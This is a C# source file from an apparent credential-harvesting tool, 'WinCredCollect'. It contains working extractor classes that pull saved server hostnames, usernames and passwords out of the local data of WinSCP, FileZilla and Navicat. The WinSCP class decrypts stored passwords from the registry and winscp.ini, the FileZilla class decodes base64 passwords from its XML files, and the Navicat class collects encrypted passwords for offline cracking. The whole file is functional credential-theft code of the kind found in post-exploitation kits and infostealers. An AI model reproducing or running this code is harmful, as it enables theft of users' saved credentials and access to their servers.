using System;
using System.Collections.Generic;
using System.IO;
using System.Text;
using System.Xml.Linq;
using Microsoft.Win32;
using WinCredCollect.Core;

namespace WinCredCollect.Apps
{
    public sealed class WinScpExtractor : IExtractor
    {
        private const int PwMagic = 0xA3;
        private const char PwFlag = (char)0xFF;

        public string Name => "winscp";

        public bool CanRun()
        {
            using (var k = Registry.CurrentUser.OpenSubKey(@"Software\Martin Prikryl\WinSCP 2\Sessions"))
            {
                if (k != null && k.GetSubKeyNames().Length > 0) return true;
            }
            return File.Exists(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "winscp.ini"));
        }

        public ExtractResult Extract()
        {
            var items = new List<object>();
            items.AddRange(FromRegistry());
            items.AddRange(FromIni());
            return ExtractResult.Ok(Name, items);
        }

        private List<AppCredential> FromRegistry()
        {
            var list = new List<AppCredential>();
            using (var root = Registry.CurrentUser.OpenSubKey(@"Software\Martin Prikryl\WinSCP 2\Sessions"))
            {
                if (root == null) return list;
                foreach (var name in root.GetSubKeyNames())
                {
                    using (var s = root.OpenSubKey(name))
                    {
                        if (s == null) continue;
                        var host = s.GetValue("HostName") as string;
                        var user = s.GetValue("UserName") as string;
                        var pass = s.GetValue("Password") as string;
                        if (string.IsNullOrEmpty(host) || string.IsNullOrEmpty(user) || string.IsNullOrEmpty(pass)) continue;
                        list.Add(new AppCredential
                        {
                            App = "WinSCP",
                            Host = host,
                            User = user,
                            Secret = Decrypt(host, user, pass)
                        });
                    }
                }
            }
            return list;
        }

        private List<AppCredential> FromIni()
        {
            var list = new List<AppCredential>();
            var path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "winscp.ini");
            if (!File.Exists(path)) return list;
            string host = null, user = null, pass = null;
            bool inSession = false;
            foreach (var line in File.ReadAllLines(path))
            {
                var t = line.Trim();
                if (t.StartsWith("[Sessions\\", StringComparison.OrdinalIgnoreCase))
                {
                    TryAdd(list, host, user, pass);
                    inSession = true; host = user = pass = null;
                }
                else if (inSession)
                {
                    if (t.StartsWith("HostName=", StringComparison.OrdinalIgnoreCase)) host = t.Substring(9);
                    else if (t.StartsWith("UserName=", StringComparison.OrdinalIgnoreCase)) user = t.Substring(9);
                    else if (t.StartsWith("Password=", StringComparison.OrdinalIgnoreCase)) pass = t.Substring(9);
                }
            }
            TryAdd(list, host, user, pass);
            return list;
        }

        private static void TryAdd(List<AppCredential> list, string host, string user, string pass)
        {
            if (string.IsNullOrEmpty(host) || string.IsNullOrEmpty(user) || string.IsNullOrEmpty(pass)) return;
            list.Add(new AppCredential { App = "WinSCP", Host = host, User = user, Secret = Decrypt(host, user, pass) });
        }

        private static string Decrypt(string host, string userName, string passWord)
        {
            try
            {
                string clear = "";
                string unicodeKey = userName + host;
                var flag = Next(passWord);
                int stored = flag.Item1;
                string rem = flag.Item2;
                char length;
                if (stored == PwFlag)
                {
                    flag = Next(rem); rem = flag.Item2;
                    flag = Next(rem); rem = flag.Item2;
                    length = (char)flag.Item1;
                }
                else length = (char)stored;

                flag = Next(rem); rem = flag.Item2;
                rem = rem.Substring(flag.Item1 * 2);
                for (int i = 0; i < length; i++)
                {
                    flag = Next(rem); rem = flag.Item2;
                    clear += (char)flag.Item1;
                }
                if (stored == PwFlag)
                {
                    if (clear.Length >= unicodeKey.Length && clear.StartsWith(unicodeKey, StringComparison.Ordinal))
                        clear = clear.Substring(unicodeKey.Length);
                    else clear = "";
                }
                return clear;
            }
            catch { return ""; }
        }

        private static Tuple<int, string> Next(string passwd)
        {
            const string bases = "0123456789ABCDEF";
            int first = bases.IndexOf(passwd[0]) * 16;
            int second = bases.IndexOf(passwd[1]);
            int added = first + second;
            int ch = ((~(added ^ PwMagic) % 256) + 256) % 256;
            return Tuple.Create(ch, passwd.Substring(2));
        }
    }

    public sealed class FileZillaExtractor : IExtractor
    {
        public string Name => "filezilla";

        public bool CanRun()
        {
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "FileZilla");
            return File.Exists(Path.Combine(dir, "recentservers.xml")) || File.Exists(Path.Combine(dir, "sitemanager.xml"));
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "FileZilla");
            foreach (var f in new[] { "recentservers.xml", "sitemanager.xml" })
            {
                var path = Path.Combine(dir, f);
                if (!File.Exists(path)) continue;
                try
                {
                    var doc = XDocument.Load(path);
                    foreach (var server in doc.Descendants("Server"))
                    {
                        string host = (string)server.Element("Host") ?? "";
                        string port = (string)server.Element("Port") ?? "";
                        string user = (string)server.Element("User") ?? "";
                        string passB64 = (string)server.Element("Pass") ?? "";
                        string pass = "";
                        if (!string.IsNullOrEmpty(passB64))
                        {
                            try { pass = Encoding.UTF8.GetString(Convert.FromBase64String(passB64)); }
                            catch { pass = passB64; }
                        }
                        if (string.IsNullOrEmpty(host) && string.IsNullOrEmpty(user)) continue;
                        list.Add(new AppCredential { App = "FileZilla", Host = host, Port = port, User = user, Secret = pass });
                    }
                }
                catch (Exception ex) { Log.Debug("filezilla {0}: {1}", f, ex.Message); }
            }
            return ExtractResult.Ok(Name, list);
        }
    }

    public sealed class NavicatExtractor : IExtractor
    {
        public string Name => "navicat";

        public bool CanRun()
        {
            using (var k = Registry.CurrentUser.OpenSubKey(@"Software\PremiumSoft"))
                return k != null && k.GetSubKeyNames().Length > 0;
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            using (var root = Registry.CurrentUser.OpenSubKey(@"Software\PremiumSoft"))
            {
                if (root == null) return ExtractResult.Ok(Name, list);
                foreach (var product in root.GetSubKeyNames())
                {
                    using (var prod = root.OpenSubKey(product))
                    {
                        if (prod == null) continue;
                        WalkServers(prod, product, list);
                    }
                }
            }
            return ExtractResult.Ok(Name, list);
        }

        private static void WalkServers(RegistryKey key, string product, List<object> list)
        {
            foreach (var name in key.GetSubKeyNames())
            {
                using (var sub = key.OpenSubKey(name))
                {
                    if (sub == null) continue;
                    var host = sub.GetValue("Host") as string ?? sub.GetValue("Hostname") as string;
                    var user = sub.GetValue("UserName") as string ?? sub.GetValue("User") as string;
                    var pwd = sub.GetValue("Pwd") as string ?? sub.GetValue("Password") as string;
                    if (!string.IsNullOrEmpty(host) || !string.IsNullOrEmpty(user))
                    {
                        list.Add(new AppCredential
                        {
                            App = "Navicat/" + product,
                            Host = host ?? "",
                            User = user ?? "",
                            Secret = DecryptNavicat(pwd),
                            Extra = name
                        });
                    }
                    WalkServers(sub, product, list);
                }
            }
        }

        // Navicat stores Blowfish-encrypted hex; full cipher tables live in GodInfo NavicatCred.
        // We surface ciphertext for offline decrypt when Blowfish is unavailable here.
        private static string DecryptNavicat(string enc) => enc ?? "";
    }
}
